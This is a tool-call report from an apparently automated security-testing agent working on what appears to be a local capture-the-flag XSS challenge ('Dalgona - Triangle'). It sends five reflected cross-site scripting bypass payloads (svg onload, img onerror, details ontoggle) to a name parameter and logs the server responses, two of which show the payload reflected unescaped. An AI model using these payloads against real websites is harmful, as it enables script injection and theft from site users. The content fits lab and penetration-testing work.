# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: retry_xss_bypass_payloads
- **Call ID**: 3ENy7IyQVwAqO5q4XYx1hx2sREj

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32809
concurrent: 5
delay-seconds: 0
https: auto
keyword: onload
max-body-size: 4096
method: GET
paths: |-
    /page?name="><svg/onload=alert(/XSS/)>
    /page?name="><svg/onload=alert(String.fromCharCode(88,83,83))>
    /page?name="><img/src=x onerror=alert(/XSS/)>
    /page?name=<svg/onload=alert(document.domain)>
    /page?name="><details/open/ontoggle=alert(/XSS/)>
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] /page?name="><img/src=x onerror=alert(/XSS/)> -> Status: 0, Size: 0 bytes
[info] [5/5] /page?name="><details/open/ontoggle=alert(/XSS/)> -> Status: 200, Size: 938 bytes
[info] [1/5] /page?name="><svg/onload=alert(/XSS/)> -> Status: 200, Size: 927 bytes
[info] [4/5] /page?name=<svg/onload=alert(document.domain)> -> Status: 200, Size: 935 bytes
[info] [2/5] /page?name="><svg/onload=alert(String.fromCharCode(88,83,83))> -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #1: Found keyword 'onload' in response
[info] Request #4: Found keyword 'onload' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2195953046.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name="><img/src=x onerror=alert(/XSS/)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img/src=x onerror=alert(/XSS/)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #5 ---
Path: /page?name="><details/open/ontoggle=alert(/XSS/)>
Status: 200
Size: 938 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:39:12 GMT
Content-Length: 938


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><details/open/ontoggle=alert(/XSS/)>">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name="><svg/onload=alert(/XSS/)>
Status: 200
Size: 927 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:39:12 GMT
Content-Length: 927


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert(/XSS/)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [onload]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert(/XSS/)>">
                                                                                                      ^~~~~~~              
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #4 ---
Path: /page?name=<svg/onload=alert(document.domain)>
Status: 200
Size: 935 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:39:12 GMT
Content-Length: 935


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert(document.domain)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [onload]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert(document.domain)>">
                                                                                                    ^~~~~~~                        
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #2 ---
Path: /page?name="><svg/onload=alert(String.fromCharCode(88,83,83))>
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:39:12 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name="><img/src=x onerror=alert(/XSS/)>      0        0         
[info] 5      /page?name="><details/open/ontoggle=alert(/XS...   200      938       
[info] 1      /page?name="><svg/onload=alert(/XSS/)>             200      927       
[info] 4      /page?name=<svg/onload=alert(document.domain)>     200      935       
[info] 2      /page?name="><svg/onload=alert(String.fromCha...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
